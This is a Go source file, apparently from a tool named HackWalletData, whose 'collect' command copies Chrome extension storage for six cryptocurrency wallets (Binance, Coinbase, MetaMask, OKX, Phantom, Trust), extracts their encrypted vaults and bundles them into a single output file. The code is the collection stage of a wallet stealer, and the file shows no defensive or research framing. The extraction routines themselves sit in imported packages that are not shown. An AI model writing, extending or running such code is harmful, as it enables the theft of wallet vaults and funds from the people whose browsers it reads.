package app

import (
	"context"
	"errors"
	"flag"
	"fmt"
	"io"

	"github.com/slimwang/HackWalletData/internal/bundle"
	"github.com/slimwang/HackWalletData/internal/collector/chrome"
	"github.com/slimwang/HackWalletData/internal/wallet"
	"github.com/slimwang/HackWalletData/internal/wallet/binance"
	"github.com/slimwang/HackWalletData/internal/wallet/coinbase"
	"github.com/slimwang/HackWalletData/internal/wallet/metamask"
	"github.com/slimwang/HackWalletData/internal/wallet/okx"
	"github.com/slimwang/HackWalletData/internal/wallet/phantom"
	"github.com/slimwang/HackWalletData/internal/wallet/trust"
)

func runCollect(args []string, stdout, stderr io.Writer) int {
	flags := newFlagSet("collect", stderr, func() {
		fmt.Fprintln(stderr, "Usage: HackWalletData [collect] [-o Vaults.hwd]")
	})
	output := "Vaults.hwd"
	flags.StringVar(&output, "o", output, "output .hwd path")
	flags.StringVar(&output, "output", output, "output .hwd path")
	if err := flags.Parse(args); err != nil {
		if errors.Is(err, flag.ErrHelp) {
			return 0
		}
		return 2
	}
	if flags.NArg() != 0 {
		fmt.Fprintln(stderr, "collect accepts no positional arguments")
		return 2
	}

	targets, collectionWarnings, cleanup, err := chrome.Collect(context.Background(), map[string]chrome.ExtensionLocation{
		binance.Name:  {ID: binance.ExtensionID, Storage: chrome.LocalExtensionSettings},
		coinbase.Name: {ID: coinbase.ExtensionID, Storage: chrome.IndexedDB},
		metamask.Name: {ID: metamask.ExtensionID, Storage: chrome.LocalExtensionSettings},
		okx.Name:      {ID: okx.ExtensionID, Storage: chrome.LocalExtensionSettings},
		phantom.Name:  {ID: phantom.ExtensionID, Storage: chrome.LocalExtensionSettings},
		trust.Name:    {ID: trust.ExtensionID, Storage: chrome.LocalExtensionSettings},
	})
	if err != nil {
		fmt.Fprintf(stderr, "[ERROR] %v\n", err)
		return 1
	}
	defer func() {
		if err := cleanup(); err != nil {
			fmt.Fprintf(stderr, "[WARN] temporary copy cleanup failed: %v\n", err)
		}
	}()

	warnings := make([]wallet.Warning, 0, len(collectionWarnings))
	for _, warning := range collectionWarnings {
		warnings = append(warnings, wallet.Warning{Code: warning.Code, Message: warning.Message})
		fmt.Fprintf(stderr, "[WARN] %s\n", warning.Message)
	}
	vaults, extractionWarnings := extractVaults(targets, stderr)
	warnings = append(warnings, extractionWarnings...)
	if len(vaults) == 0 {
		fmt.Fprintln(stderr, "[ERROR] no supported wallet Vault was extracted from Chrome")
		return 1
	}
	result := bundle.New(Build.Version, vaults, warnings)
	if err := bundle.Write(output, result); err != nil {
		fmt.Fprintf(stderr, "[ERROR] %v\n", err)
		return 1
	}
	fmt.Fprintf(stdout, "wrote %d vault(s) to %s\n", len(vaults), output)
	if len(warnings) > 0 {
		return 3
	}
	return 0
}

func extractVaults(targets []chrome.CollectedTarget, stderr io.Writer) ([]wallet.VaultRecord, []wallet.Warning) {
	var vaults []wallet.VaultRecord
	var warnings []wallet.Warning
	for _, target := range targets {
		extracted, extractionWarnings, err := extractTarget(target)
		if err != nil {
			warning := wallet.Warning{
				Code:    "extraction_failed",
				Message: fmt.Sprintf("%s/%s/%s extraction failed: %v", target.Browser, target.Profile, target.Wallet, err),
			}
			warnings = append(warnings, warning)
			fmt.Fprintf(stderr, "[WARN] %s\n", warning.Message)
			continue
		}
		vaults = append(vaults, extracted...)
		warnings = append(warnings, extractionWarnings...)
	}
	return vaults, warnings
}

func extractTarget(target chrome.CollectedTarget) ([]wallet.VaultRecord, []wallet.Warning, error) {
	switch target.Wallet {
	case binance.Name:
		return binance.Extract(target.TempDir, target.Browser, target.Profile)
	case coinbase.Name:
		return coinbase.Extract(target.TempDir, target.Browser, target.Profile)
	case metamask.Name:
		return metamask.Extract(target.TempDir, target.Browser, target.Profile)
	case okx.Name:
		return okx.Extract(target.TempDir, target.Browser, target.Profile)
	case phantom.Name:
		return phantom.Extract(target.TempDir, target.Browser, target.Profile)
	case trust.Name:
		return trust.Extract(target.TempDir, target.Browser, target.Profile)
	default:
		return nil, nil, fmt.Errorf("unsupported collected wallet %q", target.Wallet)
	}
}
